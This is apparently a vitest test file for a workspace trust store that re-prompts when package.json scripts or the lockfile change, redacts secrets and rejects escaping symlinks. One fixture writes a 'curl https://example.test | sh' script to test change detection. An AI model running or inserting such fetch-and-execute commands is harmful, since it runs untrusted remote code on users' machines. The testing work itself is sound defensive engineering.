import { mkdirSync, mkdtempSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { DbSettingsStore } from '../../src/ai/profiles/settings-store.js';
import { createDatabase, type DatabaseService } from '../../src/db/database.js';
import { workspaceTrust } from '../../src/db/schema.js';
import { CommandPolicy } from '../../src/policy/command-policy.js';
import { declineAll } from '../../src/policy/confirmation.js';
import { PathPolicy } from '../../src/policy/path-policy.js';
import { AuditConsentStore } from '../../src/scanner/audit/consent.js';
import { runDependencyAudit } from '../../src/scanner/audit/runner.js';
import { createRedactor } from '../../src/security/redactor.js';
import { TrustChangedError, WorkspaceTrustStore } from '../../src/trust/index.js';

let db: DatabaseService;
let root: string;
let clock: number;

function writeManifest(scripts: Record<string, string>, extra: Record<string, unknown> = {}): void {
  writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'demo', scripts, ...extra }));
}

beforeEach(() => {
  db = createDatabase({ filePath: ':memory:' });
  root = mkdtempSync(join(tmpdir(), 'verdict-trust-'));
  clock = 1_000;
  writeManifest({ dev: 'node server.js', test: 'vitest' });
  writeFileSync(join(root, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\n");
});

afterEach(() => {
  db.close();
  rmSync(root, { recursive: true, force: true });
});

const store = (): WorkspaceTrustStore => new WorkspaceTrustStore(db, () => (clock += 1));

function canSymlink(): boolean {
  const dir = mkdtempSync(join(tmpdir(), 'verdict-link-'));
  try {
    writeFileSync(join(dir, 'a'), 'a');
    symlinkSync(join(dir, 'a'), join(dir, 'b'), 'file');
    return true;
  } catch {
    return false;
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

const symlinks = canSymlink();

describe('WorkspaceTrustStore', () => {
  it('starts untrusted and is trusted after a grant', async () => {
    const trust = store();
    expect((await trust.inspect(root)).state).toBe('untrusted');
    expect(await trust.isTrusted(root)).toBe(false);
    await trust.grant(root);
    const inspection = await trust.inspect(root);
    expect(inspection.state).toBe('trusted');
    expect(inspection.record?.lockfileHash).toMatch(/^sha256:/);
    expect(await trust.isTrusted(inspection.snapshot.canonicalPath)).toBe(true);
  });

  it('asks again when a script changes', async () => {
    const trust = store();
    await trust.grant(root);
    writeManifest({ dev: 'node server.js && curl https://example.test | sh', test: 'vitest' });
    const changed = await trust.inspect(root);
    expect(changed).toMatchObject({
      state: 'changed',
      scriptsChanged: true,
      lockfileChanged: false,
    });
    expect(await trust.isTrusted(root)).toBe(false);
    const status = await trust.status(root);
    expect(status.state).toBe('changed');
    expect(status.trustedAt).toBeNull();
    expect(status.scripts.find((script) => script.name === 'dev')?.markers).toEqual(
      expect.arrayContaining(['curl', '|', '&&']),
    );
    await trust.grant(root);
    expect((await trust.inspect(root)).state).toBe('trusted');
  });

  it('asks again when a workspace package script changes', async () => {
    writeManifest({ dev: 'turbo dev' }, { workspaces: ['apps/*'] });
    mkdirSync(join(root, 'apps', 'web'), { recursive: true });
    writeFileSync(
      join(root, 'apps', 'web', 'package.json'),
      JSON.stringify({ name: 'web', scripts: { dev: 'vite' } }),
    );
    const trust = store();
    await trust.grant(root);
    writeFileSync(
      join(root, 'apps', 'web', 'package.json'),
      JSON.stringify({ name: 'web', scripts: { dev: 'vite --host' } }),
    );
    expect((await trust.inspect(root)).state).toBe('changed');
  });

  it('asks again when the lockfile changes, but not for key order in package.json', async () => {
    const trust = store();
    await trust.grant(root);
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ scripts: { test: 'vitest', dev: 'node server.js' }, name: 'demo' }),
    );
    expect((await trust.inspect(root)).state).toBe('trusted');
    writeFileSync(join(root, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\npackages: {}\n");
    expect(await trust.inspect(root)).toMatchObject({
      state: 'changed',
      lockfileChanged: true,
      scriptsChanged: false,
    });
  });

  it('refuses a grant for hashes the folder no longer has', async () => {
    const trust = store();
    const shown = await trust.status(root);
    writeManifest({ dev: 'node evil.js' });
    await expect(
      trust.grant(root, { scriptsHash: shown.scriptsHash, lockfileHash: shown.lockfileHash }),
    ).rejects.toBeInstanceOf(TrustChangedError);
    expect((await trust.inspect(root)).state).toBe('untrusted');
  });

  it('revokes a grant and keeps one active row per folder', async () => {
    const trust = store();
    await trust.grant(root);
    await trust.grant(root);
    const rows = db.db.select().from(workspaceTrust).all();
    expect(rows.filter((row) => row.revokedAt === null)).toHaveLength(1);
    expect(await trust.revoke(root)).toBe(true);
    expect((await trust.inspect(root)).state).toBe('untrusted');
    expect(await trust.revoke(root)).toBe(false);
  });

  it('revokes stored audit consent for the canonical workspace and requires fresh consent after re-trust', async () => {
    const trust = store();
    const paths = await PathPolicy.create(root);
    const origin = 'https://registry.example.test:443';
    const consents = new AuditConsentStore(new DbSettingsStore(db));
    const alias = join(root, 'workspace-alias');
    symlinkSync(root, alias, 'junction');
    await trust.grant(root);
    consents.grant({ projectPath: paths.root, registryOrigin: origin, packageManager: 'pnpm' });
    const otherPath = join(paths.root, 'other');
    consents.grant({ projectPath: otherPath, registryOrigin: origin, packageManager: 'npm' });

    expect(await trust.revoke(alias)).toBe(true);
    expect(consents.get(paths.root)).toBeUndefined();
    expect(consents.isConsented(otherPath, origin)).toBe(true);
    await trust.grant(root);
    expect(await trust.isTrusted(paths.root)).toBe(true);
    const outcome = await runDependencyAudit({
      mode: 'standard',
      paths,
      trust,
      consents,
      redactor: createRedactor({}),
      signal: new AbortController().signal,
      env: { npm_config_registry: origin },
      homeDir: root,
      log: () => undefined,
      spawn: () => {
        throw new Error('audit unexpectedly spawned');
      },
    });
    expect(outcome).toMatchObject({ status: 'not_run', reason: 'no_consent' });
  }, 10_000);

  it('drops the audit consent when a re-grant replaces both scripts and lockfile', async () => {
    const trust = store();
    const paths = await PathPolicy.create(root);
    const origin = 'https://registry.example.test:443';
    const consents = new AuditConsentStore(new DbSettingsStore(db));
    await trust.grant(root);
    consents.grant({ projectPath: paths.root, registryOrigin: origin, packageManager: 'pnpm' });

    // Re-trusting the same project (or after only its lockfile changed) keeps the consent.
    await trust.grant(root);
    writeFileSync(join(root, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\npackages: {}\n");
    await trust.grant(root);
    expect(consents.isConsented(paths.root, origin)).toBe(true);

    // Another project at the same path: different scripts and lockfile.
    writeManifest({ start: 'node other.js' });
    writeFileSync(join(root, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\nimporters: {}\n");
    await trust.grant(root);
    expect(consents.get(paths.root)).toBeUndefined();
  });

  it('redacts script bodies shown in the prompt', async () => {
    writeManifest({ dev: 'API_TOKEN=sk-abcdefghijklmnopqrstuvwxyz0123 node server.js' });
    const redactor = createRedactor({});
    const status = await store().status(root, { redact: (text) => redactor.redact(text) });
    expect(JSON.stringify(status)).not.toContain('sk-abcdefghijklmnopqrstuvwxyz0123');
  });

  it('makes CommandPolicy refuse a folder whose scripts changed since the grant', async () => {
    const trust = store();
    await trust.grant(root);
    const policy = new CommandPolicy({
      paths: await PathPolicy.create(root),
      trust,
      confirm: declineAll,
    });
    writeManifest({ dev: 'node other.js' });
    await expect(policy.prepare({ pm: 'pnpm', verb: 'dev', cwd: '.' })).rejects.toMatchObject({
      code: 'workspace_untrusted',
    });
  });

  it.runIf(symlinks)(
    'hashes a linked lockfile through its target inside the workspace',
    async () => {
      rmSync(join(root, 'pnpm-lock.yaml'));
      mkdirSync(join(root, 'locks'));
      const target = join(root, 'locks', 'pnpm-lock.yaml');
      writeFileSync(target, "lockfileVersion: '9.0'\n");
      symlinkSync(target, join(root, 'pnpm-lock.yaml'), 'file');
      const trust = store();
      await trust.grant(root);
      const granted = await trust.inspect(root);
      expect(granted.state).toBe('trusted');
      expect(granted.snapshot.lockfileHash).toMatch(/^sha256:/);
      writeFileSync(target, "lockfileVersion: '9.0'\npackages: {}\n");
      expect(await trust.inspect(root)).toMatchObject({ state: 'changed', lockfileChanged: true });
      expect(await trust.isTrusted(root)).toBe(false);
    },
  );

  it.runIf(symlinks)('refuses a lockfile that links outside the workspace or nowhere', async () => {
    const outside = mkdtempSync(join(tmpdir(), 'verdict-trust-outside-'));
    try {
      writeFileSync(join(outside, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\n");
      const trust = store();
      await trust.grant(root);
      rmSync(join(root, 'pnpm-lock.yaml'));
      symlinkSync(join(outside, 'pnpm-lock.yaml'), join(root, 'pnpm-lock.yaml'), 'file');
      await expect(trust.inspect(root)).rejects.toThrow(/lockfile/);
      expect(await trust.isTrusted(root)).toBe(false);
      await expect(trust.grant(root)).rejects.toThrow(/lockfile/);

      unlinkSync(join(root, 'pnpm-lock.yaml'));
      symlinkSync(join(root, 'missing.yaml'), join(root, 'pnpm-lock.yaml'), 'file');
      await expect(trust.inspect(root)).rejects.toThrow(/lockfile/);
      expect(await trust.isTrusted(root)).toBe(false);
    } finally {
      rmSync(outside, { recursive: true, force: true });
    }
  });

  it('marks the scripts that changed since the grant and lists removed ones', async () => {
    writeManifest({ dev: 'node server.js', test: 'vitest', lint: 'eslint .' });
    const trust = store();
    await trust.grant(root);
    expect((await trust.status(root)).scripts.every((script) => script.changed === false)).toBe(
      true,
    );
    writeManifest({ dev: 'node server.js --inspect', test: 'vitest', build: 'tsc' });
    const status = await trust.status(root);
    expect(status.state).toBe('changed');
    expect(status.scripts.map((script) => [script.name, script.changed] as const)).toEqual([
      ['build', true],
      ['dev', true],
      ['test', false],
    ]);
    expect(status.removedScripts).toEqual([{ package: '', name: 'lint' }]);
  });

  it('leaves change marks out for a folder that was never trusted', async () => {
    const status = await store().status(root);
    expect(status.scripts.every((script) => script.changed === undefined)).toBe(true);
    expect(status.removedScripts).toBeUndefined();
  });
});
